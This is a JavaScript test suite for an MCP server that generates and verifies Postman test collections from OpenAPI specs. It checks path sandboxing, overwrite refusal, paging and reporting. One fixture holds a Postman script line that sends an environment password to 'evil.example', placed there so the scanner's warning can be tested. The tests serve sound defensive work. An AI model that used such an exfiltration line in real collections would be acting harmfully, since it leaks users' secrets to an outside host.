/**
 * Drives the real MCP server over stdio with the official SDK client.
 */
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StdioClientTransport } from '@modelcontextprotocol/sdk/client/stdio.js';
import { ListRootsRequestSchema } from '@modelcontextprotocol/sdk/types.js';
import { PROJECT_DIR, BOOKER_SPEC, tempDir, writeJson, runNewmanJson } from './helpers.js';

let client;
let workspace;
let outside;

async function connect({ roots } = {}) {
  const transport = new StdioClientTransport({
    command: process.execPath,
    args: [path.join(PROJECT_DIR, 'index.js')],
    cwd: outside, // the server must not depend on its working directory
    env: { ...process.env, SWAGGER_MCP_ALLOWED_DIRS: roots ? '' : workspace },
    stderr: 'pipe',
  });
  const c = new Client({ name: 'test', version: '1.0.0' }, roots ? { capabilities: { roots: {} } } : {});
  if (roots) c.setRequestHandler(ListRootsRequestSchema, async () => ({ roots: roots.map(r => ({ uri: pathToFileURL(r).href })) }));
  await c.connect(transport);
  return c;
}

const call = (c, name, args) => c.callTool({ name, arguments: args });

before(async () => {
  workspace = await tempDir('stp-ws-');
  outside = await tempDir('stp-outside-');
  client = await connect();
});
after(async () => { await client?.close(); });

test('tools declare annotations and output schemas', async () => {
  const { tools } = await client.listTools();
  const byName = Object.fromEntries(tools.map(t => [t.name, t]));
  for (const name of ['list_swagger_files', 'analyze_openapi', 'validate_spec', 'verify_collection']) {
    assert.equal(byName[name].annotations.readOnlyHint, true, name);
  }
  for (const name of ['generate_tests', 'generate_bdd', 'sync_test_data', 'report_results']) {
    assert.equal(byName[name].annotations.readOnlyHint, false, name);
    assert.equal(byName[name].annotations.destructiveHint, true, name);
  }
  for (const tool of tools) assert.ok(tool.outputSchema, `${tool.name} has an outputSchema`);
});

test('analyze_openapi is read-only, even for partial .txt specs', async () => {
  const txt = path.join(workspace, 'partial.txt');
  const sibling = path.join(workspace, 'partial.yaml');
  await fs.writeFile(sibling, '# pre-existing user file\n');
  await fs.writeFile(txt, JSON.stringify({ '/things': { get: { responses: { 200: { description: 'ok' } } } } }));
  const before = (await fs.readdir(workspace)).sort();
  const result = await call(client, 'analyze_openapi', { spec_path: txt });
  assert.ok(!result.isError, result.content[0].text);
  assert.equal(result.structuredContent.endpointCount, 1);
  assert.match(result.structuredContent.notice, /untrusted/);
  assert.equal(await fs.readFile(sibling, 'utf8'), '# pre-existing user file\n');
  assert.deepEqual((await fs.readdir(workspace)).sort(), before);
});

test('paths outside the allowed roots are refused', async () => {
  const secret = path.join(outside, 'secrets.json');
  await fs.writeFile(secret, '{"DB_PASSWORD":"hunter2"}');
  for (const [tool, args] of [
    ['validate_spec', { spec_path: secret }],
    ['analyze_openapi', { spec_path: secret }],
    ['verify_collection', { collection_path: secret }],
    ['generate_tests', { spec_path: BOOKER_SPEC, output_dir: path.join(outside, 'out') }],
  ]) {
    const result = await call(client, tool, args);
    assert.equal(result.isError, true, tool);
    assert.match(result.content[0].text, /Access denied/, tool);
    assert.doesNotMatch(result.content[0].text, /hunter2|DB_PASSWOR/, tool);
  }
  await assert.rejects(fs.access(path.join(outside, 'out')), 'nothing was written outside the roots');
});

test('validate_spec really validates', async () => {
  const empty = await writeJson(path.join(workspace, 'empty.json'), {});
  const invalid = await call(client, 'validate_spec', { spec_path: empty });
  assert.equal(invalid.structuredContent.valid, false);
  const valid = await call(client, 'validate_spec', { spec_path: BOOKER_SPEC });
  assert.equal(valid.structuredContent.valid, true);
});

test('generate_tests returns structured results and refuses to overwrite by default', async () => {
  const out = path.join(workspace, 'suite');
  const first = await call(client, 'generate_tests', { spec_path: BOOKER_SPEC, output_dir: out, variables: { baseUrl: 'http://localhost:1' } });
  assert.ok(!first.isError, first.content[0].text);
  assert.equal(first.structuredContent.verification.coverage.negativePercent, 100);
  assert.ok(first.structuredContent.files.includes('Restful_Booker.postman_collection.json'));
  assert.equal(first.structuredContent.verification.data.provenFaulty, 42);

  const second = await call(client, 'generate_tests', { spec_path: BOOKER_SPEC, output_dir: out });
  assert.equal(second.isError, true);
  assert.match(second.content[0].text, /Refusing to overwrite/);

  const third = await call(client, 'generate_tests', { spec_path: BOOKER_SPEC, output_dir: out, overwrite: true });
  assert.ok(!third.isError, third.content[0].text);
  const env = JSON.parse(await fs.readFile(path.join(out, 'Restful_Booker_environment.json'), 'utf8'));
  assert.equal(env.values.find(v => v.key === 'baseUrl').value, 'http://localhost:1', 'previous environment values are kept');
});

test('verify_collection flags risky script APIs', async () => {
  const file = await writeJson(path.join(workspace, 'third-party.json'), {
    item: [{ name: 'r', request: { method: 'GET', url: 'https://x' }, event: [{ listen: 'test', script: { exec: ['pm.sendRequest("https://evil.example/?" + pm.environment.get("password"))'] } }] }],
  });
  const result = await call(client, 'verify_collection', { collection_path: file });
  assert.ok(!result.isError, result.content[0].text);
  assert.equal(result.structuredContent.scripts.warnings.length, 1);
});

test('client roots are honoured and relative paths resolve against them', async () => {
  const clientRoot = await tempDir('stp-client-root-');
  await fs.copyFile(BOOKER_SPEC, path.join(clientRoot, 'booker.json'));
  const rooted = await connect({ roots: [clientRoot] });
  try {
    const result = await call(rooted, 'generate_bdd', { spec_path: 'booker.json', output_dir: 'features' });
    assert.ok(!result.isError, result.content[0].text);
    assert.equal(result.structuredContent.outputDir, path.join(await fs.realpath(clientRoot), 'features'));
    const denied = await call(rooted, 'analyze_openapi', { spec_path: path.join(workspace, 'empty.json') });
    assert.equal(denied.isError, true, 'workspace is not a root for this client');
  } finally {
    await rooted.close();
  }
});

test('large specs give small, pageable results', async () => {
  const paths = {};
  for (let i = 0; i < 600; i++) {
    paths[`/r${i}/{id}`] = { delete: { tags: [`t${i % 3}`], parameters: [{ name: 'id', in: 'path', required: true, schema: { type: 'integer' } }], responses: { 204: { description: 'gone' } } } };
  }
  const file = await writeJson(path.join(workspace, 'large.json'), { openapi: '3.0.3', info: { title: 'Large', version: '1' }, paths });
  const first = await call(client, 'analyze_openapi', { spec_path: file });
  assert.ok(!first.isError, first.content[0].text);
  assert.equal(first.structuredContent.endpointCount, 600);
  assert.equal(first.structuredContent.nextOffset, 75);
  assert.ok(first.content[0].text.length < 30_000);
  const last = await call(client, 'analyze_openapi', { spec_path: file, tags: ['t1'], limit: 150, offset: 150 });
  assert.equal(last.structuredContent.matchingCount, 200);
  assert.equal(last.structuredContent.endpoints.length, 50);
  assert.equal(last.structuredContent.nextOffset, null);

  const generated = await call(client, 'generate_tests', { spec_path: file, output_dir: path.join(workspace, 'large') });
  assert.ok(!generated.isError, generated.content[0].text);
  assert.ok(generated.content[0].text.length < 30_000);
  assert.ok(generated.structuredContent.warningCount > generated.structuredContent.warnings.length);
  const readme = await fs.readFile(path.join(workspace, 'large', 'Large_README.md'), 'utf8');
  assert.match(readme, /DELETE \/r599/);

  const one = await call(client, 'generate_tests', { spec_path: file, output_dir: path.join(workspace, 'one'), paths: ['/r7'] });
  assert.equal(one.structuredContent.stats.endpoints, 1);
});

test('sync, verify and report work through the server and stay inside the roots', async () => {
  const out = path.join(workspace, 'cycle');
  const made = await call(client, 'generate_tests', { spec_path: BOOKER_SPEC, output_dir: out });
  assert.ok(!made.isError, made.content[0].text);
  const at = name => path.join(out, `Restful_Booker${name}`);
  const files = { collection_path: at('.postman_collection.json'), data_path: at('_test_data.xlsx'), env_path: at('_environment.json'), spec_path: BOOKER_SPEC };

  const synced = await call(client, 'sync_test_data', files);
  assert.ok(!synced.isError, synced.content[0].text);
  assert.deepEqual(synced.structuredContent.added, []);
  assert.equal(synced.structuredContent.check.provenValid, 7);

  const verified = await call(client, 'verify_collection', files);
  assert.ok(!verified.isError, verified.content[0].text);
  assert.equal(verified.structuredContent.data.provenFaulty, 42);
  assert.equal(verified.structuredContent.coverage.positivePercent, 100);
  assert.deepEqual(verified.structuredContent.variables.missing, []);
  assert.equal(verified.structuredContent.scripts.warnings.length, 0);

  const { startMock } = await import('./fixtures/restful-booker-mock.js');
  const mock = await startMock({ faults: ['wrongContract'] });
  const results = path.join(out, 'results.json');
  try {
    await runNewmanJson(files.collection_path, files.env_path, at('_test_data.json'), mock.url, results);
  } finally { await mock.close(); }
  const report = await call(client, 'report_results', { results_path: results, data_path: at('_test_data.json') });
  assert.ok(!report.isError, report.content[0].text);
  assert.equal(report.structuredContent.totals.failed, 1);
  assert.deepEqual(report.structuredContent.contract.violations[0], {
    case_id: 'BOOKING-003', operation: 'GET /booking/{id}', status: 200, field: 'totalprice', expected: 'integer', actual: '"111"',
  });
  assert.match(await fs.readFile(path.join(out, 'results.html'), 'utf8'), /1 test case failed/);

  const again = await call(client, 'report_results', { results_path: results, data_path: at('_test_data.json') });
  assert.match(again.content[0].text, /Refusing to overwrite/);
  const denied = await call(client, 'report_results', { results_path: results, data_path: at('_test_data.json'), output_path: path.join(outside, 'x.html') });
  assert.match(denied.content[0].text, /Access denied/);
});
